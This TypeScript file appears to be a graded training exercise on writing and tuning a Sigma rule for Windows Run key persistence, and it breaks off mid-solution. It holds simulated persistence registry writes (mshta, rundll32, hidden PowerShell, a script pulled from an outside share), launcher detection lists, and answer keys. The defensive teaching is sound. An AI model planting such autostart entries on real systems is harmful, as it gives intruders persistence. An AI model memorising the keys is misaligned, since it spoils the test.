/**
 * Detection Forge, room "forge-run-keys": a Sigma rule for Run key persistence
 * (ATT&CK T1547.001) over Sysmon Event ID 13 (RegistryEvent, value set), in
 * Sigma's registry_set field names. GlobalLogis (fictional), Wednesday 18 Nov 2026.
 *
 * The forge works in three passes, as the room teaches:
 *   fx1 study the replay      (fields: what the purple team's replay wrote, read off the events)
 *   fx2 repair                (rule: the production rule against the replay and a morning; budget 1)
 *   fx3 tune                  (rule: the replay plus the whole day's look-alikes; budget 1)
 *   fx4 sign it off           (report: what it catches, the accepted false hit, the filters, ATT&CK)
 *
 * The benign writes are modelled on what real software writes (OneDrive's /background value and its
 * "Delete Cached ... Binary" RunOnce clean-up, Edge's MicrosoftEdgeAutoLaunch_<hash> value, Spotify's
 * --autostart --minimized, Discord's Update.exe --processStart, a WiX Burn bundle's /burn.runonce
 * resume, Logitech's LogiLDA.dll through rundll32). The replay is inert: no payload exists, the
 * paths are names only. The hidden events in each rule step are server-only and punish a rule
 * fitted to the visible set: a fake "OneDrive" value, an unexpanded %PUBLIC% path, a script on a
 * strange share under IT's own value name, a fake Package Cache entry without Burn's switch.
 */
import type { MissionEvent, MissionTask } from "../types";

const MENTOR = "Ines Varga, Detection Engineer, GlobalLogis";
const P = String.raw;
const DAY = "2026-11-18";
const DOM = "GLOBALLOGIS";
const SID = "S-1-5-21-2715489340-1853317492-3901276548";

const SYS = P`C:\Windows\System32`;
const PS = `${SYS}\\WindowsPowerShell\\v1.0\\powershell.exe`;
const REG = `${SYS}\\reg.exe`;
const MSI = `${SYS}\\msiexec.exe`;
const RUN = P`\Software\Microsoft\Windows\CurrentVersion\Run`;
const RUNONCE = P`\Software\Microsoft\Windows\CurrentVersion\RunOnce`;
const HKLM_RUN = P`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`;
const HKLM_RUNONCE = P`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`;
const EDGE = P`"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"`;

/** Domain users and their relative ids (the last part of the SID). */
const RID: Record<string, number> = {
  "a.osei": 1187, "m.kowalczyk": 1203, "t.nakashima": 1142, "j.ferreira": 1266, "k.boateng": 1311,
  "d.mensah": 1420, "l.haddad": 1158, "p.oyelaran": 1239, "s.lindqvist": 1295, "r.castell": 1374,
};
const hku = (user: string) => `HKU\\${SID}-${RID[user]}`;

/** Deterministic hex for GUIDs and value-name hashes (fictional). */
function hex(seed: number, len: number): string {
  let x = seed >>> 0, out = "";
  while (out.length < len) {
    x = (Math.imul(x ^ (x >>> 15), 0x2c1b3c6d) + 0x9e3779b9) >>> 0;
    out += x.toString(16).padStart(8, "0");
  }
  return out.slice(0, len);
}
const guid = (seed: number) => { const h = hex(seed, 32); return `${h.slice(0, 8)}-${h.slice(8, 12)}-${h.slice(12, 16)}-${h.slice(16, 20)}-${h.slice(20)}`; };

interface W { host: string; user: string | "SYSTEM"; image: string; target: string; details: string; time: string }

/** One Sysmon Event ID 13 record in Sigma's registry_set field names, in Sysmon's own field order. */
function ev(id: string, label: "bad" | "good", w: W, seed: number, note?: string): MissionEvent {
  return {
    id, label, note,
    fields: {
      EventID: 13,
      RuleName: "-",
      EventType: "SetValue",
      UtcTime: `${DAY} ${w.time}`,
      ProcessGuid: `{${guid(seed)}}`,
      ProcessId: 1200 + ((seed * 53) % 9000),
      Image: w.image,
      TargetObject: w.target,
      Details: w.details,
      User: w.user === "SYSTEM" ? P`NT AUTHORITY\SYSTEM` : `${DOM}\\${w.user}`,
      Computer: `${w.host}.globallogis.example`,
    },
  };
}

// ─── Benign writers (real software's own values) ─────────────────────────────

const appdataLocal = (u: string) => `C:\\Users\\${u}\\AppData\\Local`;
const oneDrive = (u: string, host: string, time: string, seed: number, note?: string) => ev(`od-${u}`, "good", {
  host, user: u, time, image: `${appdataLocal(u)}\\Microsoft\\OneDrive\\OneDrive.exe`,
  target: `${hku(u)}${RUN}\\OneDrive`, details: `"${appdataLocal(u)}\\Microsoft\\OneDrive\\OneDrive.exe" /background`,
}, seed, note);
const edgeAuto = (u: string, host: string, time: string, seed: number, note?: string) => ev(`edge-${u}`, "good", {
  host, user: u, time, image: P`C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`,
  target: `${hku(u)}${RUN}\\MicrosoftEdgeAutoLaunch_${hex(seed, 32).toUpperCase()}`,
  details: `${EDGE} --no-startup-window --win-session-start /prefetch:5`,
}, seed, note);
const spotify = (u: string, host: string, time: string, seed: number, note?: string) => ev(`spotify-${u}`, "good", {
  host, user: u, time, image: `C:\\Users\\${u}\\AppData\\Roaming\\Spotify\\Spotify.exe`,
  target: `${hku(u)}${RUN}\\Spotify`, details: `"C:\\Users\\${u}\\AppData\\Roaming\\Spotify\\Spotify.exe" --autostart --minimized`,
}, seed, note);
const discord = (u: string, host: string, time: string, seed: number, note?: string) => ev(`discord-${u}`, "good", {
  host, user: u, time, image: `${appdataLocal(u)}\\Discord\\Update.exe`,
  target: `${hku(u)}${RUN}\\Discord`, details: `"${appdataLocal(u)}\\Discord\\Update.exe" --processStart Discord.exe`,
}, seed, note);
/** OneDrive's updater schedules the deletion of its own cached copy: "Delete Cached Update Binary" for
 * \OneDrive\Update\, "Delete Cached Standalone Update Binary" for \OneDrive\StandaloneUpdater\. */
const oneDriveCleanup = (u: string, host: string, time: string, seed: number, name: "Delete Cached Update Binary" | "Delete Cached Standalone Update Binary", note?: string) => {
  const setup = `${appdataLocal(u)}\\Microsoft\\OneDrive\\${name.includes("Standalone") ? "StandaloneUpdater" : "Update"}\\OneDriveSetup.exe`;
  return ev(`odclean-${u}`, "good", {
    host, user: u, time, image: setup,
    target: `${hku(u)}${RUNONCE}\\${name}`,
    details: `C:\\Windows\\system32\\cmd.exe /q /c del /q "${setup}"`,
  }, seed, note);
};
const logonScript = (u: string, host: string, time: string, seed: number, note?: string) => ev(`mapdrives-${u}`, "good", {
  host, user: u, time, image: REG, target: `${hku(u)}${RUN}\\GLX-MapDrives`,
  details: P`powershell.exe -NoProfile -WindowStyle Hidden -File \\globallogis.example\NETLOGON\mapdrives.ps1`,
}, seed, note);
const burn = (id: string, host: string, time: string, seed: number, exe: string, note?: string) => {
  const g = `{${guid(seed)}}`;
  const path = `C:\\ProgramData\\Package Cache\\${g}\\${exe}`;
  return ev(id, "good", { host, user: "SYSTEM", time, image: path, target: `${HKLM_RUNONCE}\\${g}`, details: `"${path}" /burn.runonce` }, seed, note);
};

// ─── The replay (purple team, GLX-LAB-07, as d.mensah) ───────────────────────

const LAB = "GLX-LAB-07";
const EDGECORE = P`C:\Users\Public\Libraries\EdgeCore\edgecore.exe`;
const REPLAY: MissionEvent[] = [
  ev("rp-01", "bad", { host: LAB, user: "d.mensah", time: "09:14:07.311", image: PS,
    target: `${hku("d.mensah")}${RUN}\\EdgeUpdateCore`, details: `"${EDGECORE}" -silent` }, 101),
  ev("rp-02", "bad", { host: LAB, user: "d.mensah", time: "09:17:42.058", image: REG,
    target: `${HKLM_RUN}\\WinTelemetry`, details: P`rundll32.exe C:\ProgramData\WinTelemetry\wtel.dll,DllRegisterServer` }, 102),
  ev("rp-03", "bad", { host: LAB, user: "d.mensah", time: "09:21:15.904", image: `${SYS}\\wscript.exe`,
    target: `${hku("d.mensah")}${RUNONCE}\\Setup`, details: P`mshta.exe "C:\Users\d.mensah\AppData\Local\Temp\inv_2611.hta"` }, 103),
  ev("rp-04", "bad", { host: LAB, user: "d.mensah", time: "09:26:33.470", image: EDGECORE,
    target: P`HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run\GLXSync`, details: P`C:\ProgramData\GLXSync\glxsync.exe` }, 104),
  ev("rp-05", "bad", { host: LAB, user: "d.mensah", time: "09:31:02.615", image: REG,
    target: `${hku("d.mensah")}\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run\\1`,
    details: P`powershell.exe -nop -w hidden -File C:\ProgramData\GLXSync\s.ps1` }, 105),
];

/** A morning of ordinary Run writes on the office floor. */
const MORNING: MissionEvent[] = [
  oneDrive("a.osei", "GLX-WS-0214", "06:58:11.402", 201),
  edgeAuto("a.osei", "GLX-WS-0214", "06:58:40.117", 202),
  oneDrive("m.kowalczyk", "GLX-WS-0331", "07:12:09.880", 203),
  edgeAuto("t.nakashima", "GLX-WS-0118", "07:31:55.263", 204),
  ev("scanagent", "good", { host: "GLX-WS-0118", user: "SYSTEM", time: "07:44:20.731", image: MSI,
    target: `${HKLM_RUN}\\GLX ScanAgent`, details: P`"C:\Program Files\GlobalLogis\ScanAgent\scanagent.exe" /tray` }, 205,
  "IT's barcode-scanner agent, pushed by the software deployment tool."),
  spotify("j.ferreira", "GLX-WS-0402", "08:03:47.019", 206),
  discord("k.boateng", "GLX-WS-0277", "08:19:30.556", 207),
  oneDrive("t.nakashima", "GLX-WS-0118", "08:26:14.692", 208),
  edgeAuto("m.kowalczyk", "GLX-WS-0331", "08:40:02.348", 209),
];

/** The rest of the day: the look-alikes that broke the last Run key rule. */
const AFTERNOON: MissionEvent[] = [
  logonScript("l.haddad", "GLX-WS-0157", "11:02:44.180", 301),
  burn("burn-python", "GLX-WS-0402", "12:15:09.937", 302, "python-3.12.7-amd64.exe", "A per-machine Python install that needs a restart to finish."),
  oneDriveCleanup("p.oyelaran", "GLX-WS-0263", "13:48:51.374", 303, "Delete Cached Standalone Update Binary"),
  ev("logilda", "good", { host: "GLX-WS-0331", user: "SYSTEM", time: "14:20:37.602", image: MSI,
    target: `${HKLM_RUN}\\Logitech Download Assistant`, details: P`C:\Windows\system32\rundll32.exe C:\Windows\System32\LogiLDA.dll,LogiFetch` }, 304,
  "Installed with the warehouse's Logitech headset software."),
  spotify("s.lindqvist", "GLX-WS-0188", "15:05:12.443", 305),
  edgeAuto("j.ferreira", "GLX-WS-0402", "16:31:48.009", 306),
];

// ─── fx1: study the replay ───────────────────────────────────────────────────

const replayText = (e: MissionEvent) => {
  const f = e.fields;
  return [
    `Event ID 13 | ${f.Computer} | Microsoft-Windows-Sysmon/Operational`,
    "Registry value set:",
    `RuleName: ${f.RuleName}`, `EventType: ${f.EventType}`, `UtcTime: ${f.UtcTime}`, `ProcessGuid: ${f.ProcessGuid}`,
    `ProcessId: ${f.ProcessId}`, `Image: ${f.Image}`, `TargetObject: ${f.TargetObject}`, `Details: ${f.Details}`, `User: ${f.User}`,
  ].join("\n");
};

export const FORGE_RUN_KEYS_STUDY: MissionTask = {
  type: "mission",
  id: "forge-run-keys-fx1",
  heading: "Read the Replay",
  mentor: MENTOR,
  story: "In September an intruder on a GlobalLogis dispatch PC came back after every reboot through a Run key, and the Run key rule had been muted for months: it fired about 1,900 times a day, on OneDrive, Edge and Spotify. This morning the purple team replayed five Run key persistence methods on the lab machine GLX-LAB-07, with Sysmon recording. Ines Varga wants a rule that fires on all five and stays near silent on the office floor. \"Nobody writes a line until they can tell me what each of these five events says.\"",
  objective: "Read the five Sysmon events of the replay and answer what they record.",
  artifacts: REPLAY.map((e, i) => ({ id: `replay-${i + 1}`, title: `Replay event ${i + 1} of 5 (${e.id})`, format: "mono" as const, body: replayText(e) })),
  steps: [
    {
      kind: "fields", id: "study", xp: 50,
      prompt: "These are the five Sysmon Event ID 13 records of the replay, as Event Viewer renders them. **Answer from the fields**: who wrote each value, where, and what it will start.",
      artifactIds: ["replay-1", "replay-2", "replay-3", "replay-4", "replay-5"],
      fields: [
        {
          id: "wow", label: "Which program wrote the value in the 32-bit registry view (WOW6432Node)? Its file name is enough.", format: "text", placeholder: "a file name",
          accept: ["edgecore.exe", P`C:\Users\Public\Libraries\EdgeCore\edgecore.exe`],
          coach: "Find the TargetObject that contains WOW6432Node, then read Image on the same event: Image is the process that wrote the value, not the program the value starts.",
          traps: [{ value: "glxsync.exe", say: "glxsync.exe is in Details: it is what the value will start. The writer is in Image." }],
        },
        {
          id: "launchers", label: "How many of the five values start their payload through a program that ships with Windows, rather than starting the attacker's own file directly?", format: "int", placeholder: "a number",
          accept: ["3"],
          coach: "Read Details only. A value that begins with a Windows program (a script host or proxy binary such as those in the reading) hands the payload to it; a value that is just a path to an .exe starts that file itself.",
        },
        {
          id: "hklm", label: "How many of the five values were written to a machine-wide hive (HKLM)?", format: "int", placeholder: "a number",
          accept: ["2"],
          coach: "TargetObject starts with the hive. HKU\\S-1-5-21-... is one user's hive (what that user calls HKCU); HKLM is the machine's.",
        },
        {
          id: "once", label: "One value deletes itself once it has run. What is the value's name?", format: "text", placeholder: "the value name",
          accept: ["Setup"],
          coach: "The value name is the last part of TargetObject. Windows deletes a value after starting it when the value sits under a RunOnce key.",
        },
        {
          id: "field", label: "Which Sysmon field holds what will start at the next logon?", format: "choice", options: ["Image", "TargetObject", "Details", "User"],
          accept: ["Details"],
          coach: "Image is the writer, TargetObject is the key and value name, User is who wrote it. The data written into the value is the command that will run.",
        },
      ],
      hint: "Each event answers three questions: who wrote (Image), where (TargetObject), what will run (Details).",
      where: "Line the five events up by TargetObject first: the hive at the front, the key in the middle, the value name at the end. Then read Details for each.",
      worked: "- **edgecore.exe** wrote the WOW6432Node value (event rp-04): the file dropped by the first value persists a second time on its own.\n- **3** values start through Windows programs: rundll32.exe (rp-02), mshta.exe (rp-03) and powershell.exe (rp-05). rp-01 and rp-04 start their own .exe.\n- **2** values sit in HKLM: rp-02 (Run) and rp-04 (WOW6432Node Run). The other three are in d.mensah's hive (HKU\\S-1-5-21-...-1420).\n- **Setup** is under RunOnce, so Windows deletes it after starting it.\n- **Details** holds the command. Image is the writer.",
      debrief: "A Run key event answers who wrote, where, and what will run. A rule that only asks where (any write to a Run key) fires on every program that starts with Windows; the who and the what are where the replay differs from the office floor.",
    },
  ],
};

// ─── fx2: write ──────────────────────────────────────────────────────────────

/** The rule in production today: copied from a community pack, it fires on OneDrive, Spotify and Discord
 * and misses all five replay methods (key too narrow, payload list pointed at AppData). */
const STARTER_BROKEN = P`title: Suspicious Run Key Value
id: 6e2a9c47-1f5d-4b08-a3c6-58d0e7b2f491
status: test
description: Copied from a community rule pack in 2025. A Run value that points into AppData or calls PowerShell.
author: GlobalLogis SOC
date: 2026-07-14
tags:
  - attack.persistence
  - attack.t1547.001
logsource:
  category: registry_set
  product: windows
detection:
  selection_key:
    TargetObject|contains: '\CurrentVersion\Run\'
  selection_payload:
    Details|contains:
      - '\AppData\'
      - 'powershell'
  condition: selection_key and selection_payload
falsepositives:
  - Unknown
level: medium
`;

const WRITE_SOLUTION = P`title: Run Key Starts a Launcher or a User-Writable Path
id: 9c4e2b71-0d3a-4f6e-8b15-2e7d9a6c4f80
status: experimental
description: A Run, RunOnce or policy Run value whose data starts a script host or proxy binary, or a file in a folder any user can write to.
author: GlobalLogis Detection Engineering
date: 2026-11-18
tags:
  - attack.persistence
  - attack.t1547.001
logsource:
  category: registry_set
  product: windows
detection:
  selection_key:
    TargetObject|contains:
      - '\Microsoft\Windows\CurrentVersion\Run'
      - '\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'
  selection_launcher:
    Details|contains:
      - 'rundll32'
      - 'regsvr32'
      - 'mshta'
      - 'wscript'
      - 'cscript'
      - 'powershell'
  selection_folder:
    Details|contains:
      - '\Users\Public\'
      - '%PUBLIC%'
      - '\ProgramData\'
      - '%ProgramData%'
      - '\AppData\Local\Temp\'
      - '%TEMP%'
      - '\Windows\Temp\'
  condition: selection_key and (selection_launcher or selection_folder)
falsepositives:
  - Installers that resume from ProgramData after a restart
level: high
`;

const WRITE_HIDDEN: MissionEvent[] = [
  ev("hid-w1", "bad", { host: "GLX-WS-0157", user: "l.haddad", time: "10:12:33.208", image: PS,
    target: `${hku("l.haddad")}${RUN}\\OneDrive`, details: P`"C:\Users\Public\OneDrive\OneDrive.exe" /background` }, 401,
  "The value is called OneDrive and its data copies OneDrive's switch, but the file sits in Public."),
  ev("hid-w2", "bad", { host: "GLX-WS-0263", user: "p.oyelaran", time: "10:40:51.774", image: REG,
    target: `${hku("p.oyelaran")}${RUN}\\SvcHelper`, details: P`%PUBLIC%\Libraries\svc\svchelper.exe` }, 402,
  "An expandable string: the data keeps %PUBLIC% unexpanded."),
  ev("hid-w3", "bad", { host: "GLX-WS-0188", user: "s.lindqvist", time: "10:55:04.390", image: REG,
    target: `${HKLM_RUN}\\WinDefendUpd`, details: P`REGSVR32.EXE /s C:\ProgramData\WinDefendUpd\upd.dll` }, 403,
  "Another proxy binary, in capitals."),
  oneDrive("r.castell", "GLX-WS-0349", "07:05:26.116", 404, "OneDrive started from its own per-user folder with its usual switch."),
  edgeAuto("p.oyelaran", "GLX-WS-0263", "07:49:58.501", 405, "Edge's own startup-boost value, written by msedge.exe from Program Files."),
  discord("s.lindqvist", "GLX-WS-0188", "08:52:17.264", 406, "Discord's updater registering itself from the user's own AppData."),
  burn("hid-burn", "GLX-WS-0349", "09:58:42.033", 407, "python-3.12.7-amd64.exe", "A Python install that resumes after a restart, from the Package Cache in ProgramData."),
];

export const FORGE_RUN_KEYS_WRITE: MissionTask = {
  type: "mission",
  id: "forge-run-keys-fx2",
  heading: "Repair: the Production Rule Against the Replay",
  mentor: MENTOR,
  story: "After the old rule was muted, someone put a community rule into production in July. It is live today, and it stayed quiet in September too. Ines puts it on the bench next to the replay and this morning's Run writes from the office floor. \"It fired on OneDrive all summer and nobody asked what it misses. Run it, find both defects, and repair it. Budget: one false hit, on what you see and on what the grader holds back together. Miss one of the five and it does not ship.\"",
  objective: "Repair the production Run key rule so it catches all five replay events within a budget of one false hit.",
  events: [...REPLAY, ...MORNING],
  steps: [
    {
      kind: "rule", id: "write", xp: 100, language: "sigma", fpBudget: 1,
      prompt: "The test set holds the replay (malicious) and a morning of ordinary Run writes (clean), as Sysmon Event ID 13 in Sigma's `registry_set` field names.\n1. Run the production rule as it is. Note which replay events it misses and which clean events it hits.\n2. Find the defect in the key block and the defect in the payload block.\n3. Repair both and run again. **Every malicious event must match, here and in the hidden set, with at most one false hit in all.**",
      starter: STARTER_BROKEN,
      hidden: { events: WRITE_HIDDEN },
      hint: "Two defects. The key block ends in a backslash after Run, so RunOnce and the policy Run key never match. The payload block asks about AppData, which is where OneDrive, Spotify and Discord live. Ask instead: does the value hand its payload to a Windows launcher, or start a file from a folder any user can write to?",
      where: "Put the key in one block, the launchers (rundll32, regsvr32, mshta, wscript, cscript, powershell) in a second and the user-writable folders (\\Users\\Public\\, \\ProgramData\\, \\AppData\\Local\\Temp\\, \\Windows\\Temp\\) in a third, then `selection_key and (selection_launcher or selection_folder)`. Data written as an expandable string keeps `%PUBLIC%`, `%ProgramData%` or `%TEMP%` unexpanded: list those spellings too. Do not filter on value names: an attacker picks the name.",
      worked: "```yaml\n" + WRITE_SOLUTION + "```\nThe key block keeps the rule on the autostart locations, including RunOnce, the WOW6432Node view and the policy Run key (all contain the listed paths). The launcher and folder blocks describe the payload, and `or` between them covers both kinds the replay used. OneDrive, Edge, Spotify, Discord and the scan agent start files from their own install folders, so they stay quiet. The one hidden false hit is a Python installer resuming from `C:\\ProgramData\\Package Cache`: inside the budget today, and the reason the next step exists.",
      debrief: "The production rule asked the wrong two questions: a key path that left out RunOnce and the policy key, and a payload list built around AppData, which is where honest per-user software installs. The rule that ships asks where and what: a Run value that starts a script host or a proxy binary, or a file in a folder every user can write to. Matching on value names would have been beaten by a value simply called OneDrive.",
      solution: { source: WRITE_SOLUTION },
    },
  ],
};

// ─── fx3: tune ───────────────────────────────────────────────────────────────

const TUNE_SOLUTION = P`title: Run Key Starts a Launcher or a User-Writable Path
id: 9c4e2b71-0d3a-4f6e-8b15-2e7d9a6c4f80
status: test
description: A Run, RunOnce or policy Run value whose data starts a script host or proxy binary, or a file in a folder any user can write to. IT's drive-mapping script and Burn installer resumes are filtered narrowly.
author: GlobalLogis Detection Engineering
date: 2026-11-18
tags:
  - attack.persistence
  - attack.t1547.001
logsource:
  category: registry_set
  product: windows
detection:
  selection_key:
    TargetObject|contains:
      - '\Microsoft\Windows\CurrentVersion\Run'
      - '\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'
  selection_launcher:
    Details|contains:
      - 'rundll32'
      - 'regsvr32'
      - 'mshta'
      - 'wscript'
      - 'cscript'
      - 'powershell'
  selection_folder:
    Details|contains:
      - '\Users\Public\'
      - '%PUBLIC%'
      - '\ProgramData\'
      - '%ProgramData%'
      - '\AppData\Local\Temp\'
      - '%TEMP%'
      - '\Windows\Temp\'
  filter_it_drive_mapping:
    Details|endswith: '-File \\\\globallogis.example\NETLOGON\mapdrives.ps1'
  filter_burn_resume:
    TargetObject|contains: '\CurrentVersion\RunOnce\'
    Details|contains|all:
      - ':\ProgramData\Package Cache\{'
      - '" /burn.runonce'
  condition: selection_key and (selection_launcher or selection_folder) and not 1 of filter_*
falsepositives:
  - Logitech Download Assistant (rundll32 LogiLDA.dll,LogiFetch), accepted and documented
level: high
`;

const TUNE_HIDDEN: MissionEvent[] = [
  ev("hid-t1", "bad", { host: "GLX-WS-0214", user: "a.osei", time: "17:20:18.552", image: REG,
    target: `${hku("a.osei")}${RUN}\\GLX-MapDrives`, details: P`powershell.exe -NoProfile -WindowStyle Hidden -File \\198.51.100.23\drop\mapdrives.ps1` }, 501,
  "IT's value name and IT's switches, but a script on a share outside the company."),
  ev("hid-t2", "bad", { host: "GLX-WS-0277", user: "k.boateng", time: "17:41:09.913", image: P`C:\Users\Public\Libraries\upd.exe`,
    target: `${hku("k.boateng")}${RUNONCE}\\{5D21A8E3-77C4-4B0E-9F6A-0C3E18B2D947}`, details: P`"C:\ProgramData\Package Cache\{5D21A8E3-77C4-4B0E-9F6A-0C3E18B2D947}\glxupd.exe"` }, 502,
  "A RunOnce entry dressed as an installer resume, without the installer's switch."),
  ev("hid-t3", "bad", { host: "GLX-WS-0349", user: "r.castell", time: "18:02:57.170", image: PS,
    target: `${hku("r.castell")}${RUN}\\CoreSync`, details: P`rundll32.exe %PUBLIC%\Libraries\svc\core.dll,Start` }, 503,
  "A Windows launcher handing a DLL from a folder every user can write to."),
  logonScript("m.kowalczyk", "GLX-WS-0331", "07:58:03.661", 504, "IT's drive-mapping value for another user."),
  burn("hid-vcredist", "GLX-WS-0118", "12:44:26.085", 505, "VC_redist.x64.exe", "A Visual C++ runtime bundle resuming after a restart."),
  oneDriveCleanup("t.nakashima", "GLX-WS-0118", "13:12:40.297", 506, "Delete Cached Update Binary", "OneDrive's updater scheduling the removal of its own cached setup file."),
  spotify("k.boateng", "GLX-WS-0277", "15:46:33.818", 507, "Spotify's autostart value pointing at its own install in Roaming."),
  edgeAuto("r.castell", "GLX-WS-0349", "16:58:21.405", 508, "Edge's own startup-boost value, written by msedge.exe from Program Files."),
];

export const FORGE_RUN_KEYS_TUNE: MissionTask = {
  type: "mission",
  id: "forge-run-keys-fx3",
  heading: "Tune: the Whole Day",
  mentor: MENTOR,
  story: "The draft ran on the rest of Wednesday and came back with false hits: IT's drive-mapping script, an installer resuming after a restart, a Logitech helper. Ines is not alarmed. \"This is what the old rule died of. Each one gets a filter as narrow as its own fingerprint, or it gets accepted and written down. Budget: one false hit. Not one more, and nothing from the replay lost.\"",
  objective: "Tune the draft so it still catches the replay and raises at most one false hit on the whole day.",
  events: [...REPLAY, ...MORNING, ...AFTERNOON],
  steps: [
    {
      kind: "rule", id: "tune", xp: 120, language: "sigma", fpBudget: 1,
      prompt: "The starter is the rule from the last step. The test set now holds the whole day. **Run it, read every clean event it matches, and filter each one by its own fingerprint, never by a value name or a user.** The hidden set holds more of the same look-alikes on other machines and three more replay variants. Every malicious event must match; one false hit is allowed in all.",
      starter: WRITE_SOLUTION,
      hidden: { events: TUNE_HIDDEN },
      hint: "Three clean events fire. Two have a fingerprint that the attacker variants do not share and need a filter. The third is a fixed vendor value: accept it within the budget, or filter it by its exact data.",
      where: "IT's script: the exact script path on the company's NETLOGON share, matched with `endswith`. In a Sigma value a backslash pair stands for ONE literal backslash, so the two backslashes in front of a server name are written as four: `-File \\\\\\\\globallogis.example\\NETLOGON\\mapdrives.ps1`. The Burn resume: a RunOnce key, data in `:\\ProgramData\\Package Cache\\{`, and the `/burn.runonce` switch, all together (`|all` and a second field in the same block). Then `and not 1 of filter_*`. The Logitech value starts a DLL in System32 through rundll32. Its data is fixed and System32 is writable only by administrators, so you may take it as the one false hit within the budget, or filter it with an exact match on its full data plus the value name. Either is safe; write down which you chose.",
      worked: "```yaml\n" + TUNE_SOLUTION + "```\nEach filter is the look-alike's full fingerprint. The drive-mapping filter needs the exact script on the company share, so the same switches pointing at `\\\\198.51.100.23\\drop` still fire. The Burn filter needs the RunOnce key, the Package Cache folder and the Burn switch together, so a RunOnce value that only borrows the folder still fires. OneDrive's `cmd.exe /q /c del` clean-up never matched, because cmd is not in the launcher list. The Logitech value stays as the one documented false positive; an exact-match filter on its full data would have been equally safe.",
      debrief: "Tuning is a filter per look-alike, each as narrow as that software's own fingerprint, plus a written decision about what you accept. A filter on a value name or a whole folder would have hidden two of the hidden variants.",
      solution: { source: TUNE_SOLUTION },
    },
  ],
};

// ─── fx4: sign it off ────────────────────────────────────────────────────────

export const FORGE_RUN_KEYS_SIGNOFF: MissionTask = {
  type: "mission",
  id: "forge-run-keys-fx4",
  heading: "Open the Pull Request",
  mentor: MENTOR,
  story: "At GlobalLogis a rule reaches production only through a pull request to the detection repository, and the on-call analyst reads its description the first time the rule fires. Ines reviews them with a red pen. \"Short. What was wrong and what you changed, what the tests showed, what you let through on purpose, why the filters are safe, and the technique.\"",
  objective: "Write the pull request description that replaces the production Run key rule with the repaired and tuned one.",
  steps: [
    {
      kind: "report", id: "note", xp: 60,
      prompt: "Write the pull request description, one slot per section. The checklist reads for facts, not length.",
      slots: [
        {
          id: "change", label: "What was wrong and what changed", maxWords: 70, placeholder: "The two defects of the production rule, and the repair.",
          checks: [
            { label: "the key defect: RunOnce and the policy Run key were not matched", anyOf: ["runonce", "policy", "policies"] },
            { label: "the payload defect: the AppData list hit honest software and missed the replay", anyOf: ["appdata"] },
          ],
        },
        {
          id: "tests", label: "Test results", maxWords: 50, placeholder: "The replay, the day, the budget.",
          checks: [
            { label: "all five replay methods match", anyOf: ["all five", "five of five", "5/5", "5 of 5", "every replay", "all 5"] },
            { label: "the false hits stay within the budget of one", anyOf: ["one false", "1 false", "budget", "single false"] },
          ],
        },
        {
          id: "catches", label: "What the rule catches", maxWords: 60, placeholder: "Which keys, and which two kinds of payload.",
          checks: [
            { label: "the Run keys it watches (Run, RunOnce or the policy Run key)", anyOf: ["runonce", "run key", "run keys", "re:\\brun\\b"] },
            { label: "the launcher half (a script host or proxy binary such as rundll32, mshta, powershell)", anyOf: ["rundll32", "mshta", "powershell", "regsvr32", "wscript", "launcher", "script host", "proxy binar"] },
            { label: "the folder half (a folder any user can write to: Public, ProgramData, Temp)", anyOf: ["public", "programdata", "temp", "user-writable", "user writable", "writable"] },
          ],
        },
        {
          id: "accepted", label: "The false positive you accepted or filtered exactly, and why", maxWords: 50, placeholder: "Which software, and why accepting or an exact filter is safe.",
          checks: [
            { label: "names the Logitech value (LogiLDA.dll through rundll32)", anyOf: ["logitech", "logilda"] },
            { label: "why that is safe: it fits the budget, or its fixed data in System32 allows an exact-match filter", anyOf: ["budget", "cheaper", "one alert", "one false", "exact", "system32", "fixed", "accept", "filter"] },
          ],
          forbidden: [{ pattern: "re:\\bonedrive\\b.*accept", say: "OneDrive never matched the tuned rule: its value starts its own file from its install folder." }],
        },
        {
          id: "filters", label: "Why the two filters are safe", maxWords: 70, placeholder: "What each filter requires.",
          checks: [
            { label: "the drive-mapping filter needs the exact script on the company's NETLOGON share", anyOf: ["netlogon", "mapdrives"] },
            { label: "the installer filter needs RunOnce, the Package Cache folder and /burn.runonce together", anyOf: ["burn.runonce", "package cache"] },
          ],
        },
        {
          id: "attack", label: "ATT&CK", maxWords: 20, placeholder: "Technique ID and name.",
          checks: [{ label: "T1547.001 (Registry Run Keys / Startup Folder)", anyOf: ["T1547.001"] }],
        },
      ],
      hint: "Six sections: the two defects and the repair, the test results, what the rule catches, the one accepted false hit, the fingerprint each filter needs, the sub-technique.",
      where: "The tuned rule's falsepositives line names the accepted value; its two filter blocks name what each requires; its tags carry the technique.",
      worked: "- **What changed:** the production rule matched only the plain Run key path, so RunOnce and the policy Run key never fired, and its payload list asked for AppData, which hit OneDrive, Spotify and Discord and missed every replay value. The key block now covers Run, RunOnce, WOW6432Node and the policy key; the payload asks for a launcher or a user-writable folder.\n- **Tests:** all five replay methods match, on the test set and the hidden set; one false hit (Logitech) in the whole day, within the budget of one.\n- **Catches:** a value set under Run, RunOnce, the WOW6432Node Run view or the policy Run key whose data starts rundll32, regsvr32, mshta, wscript, cscript or powershell, or a file in Public, ProgramData or a Temp folder (also written as %PUBLIC%, %ProgramData%, %TEMP%).\n- **Accepted:** Logitech Download Assistant (rundll32 LogiLDA.dll,LogiFetch from System32). One known alert a day fits the budget of one false hit. Its data is fixed and its DLL sits in an admin-only folder, so an exact-match filter would also have been safe.\n- **Filters:** IT's drive mapping only when the data ends in the exact mapdrives.ps1 path on the NETLOGON share; Burn resumes only under RunOnce, from Package Cache, with /burn.runonce. Neither uses a value name or a user.\n- **ATT&CK:** T1547.001, Registry Run Keys / Startup Folder (Persistence).",
      debrief: "The pull request is the rule's manual and its audit trail: the reviewer sees why the old rule failed and what the tests proved, and the next analyst learns what an alert means, which alert is expected, and why the exceptions cannot hide the attack.",
      solution: { slots: {
        change: "The production rule matched only the plain Run key, so RunOnce and the policy Run key never fired, and its AppData payload list hit OneDrive, Spotify and Discord while missing the replay. Now the key block covers all Run keys and the payload asks for a launcher or a user-writable folder.",
        tests: "All five replay methods match on the test set and the hidden set; one false hit in the day, within the budget of one.",
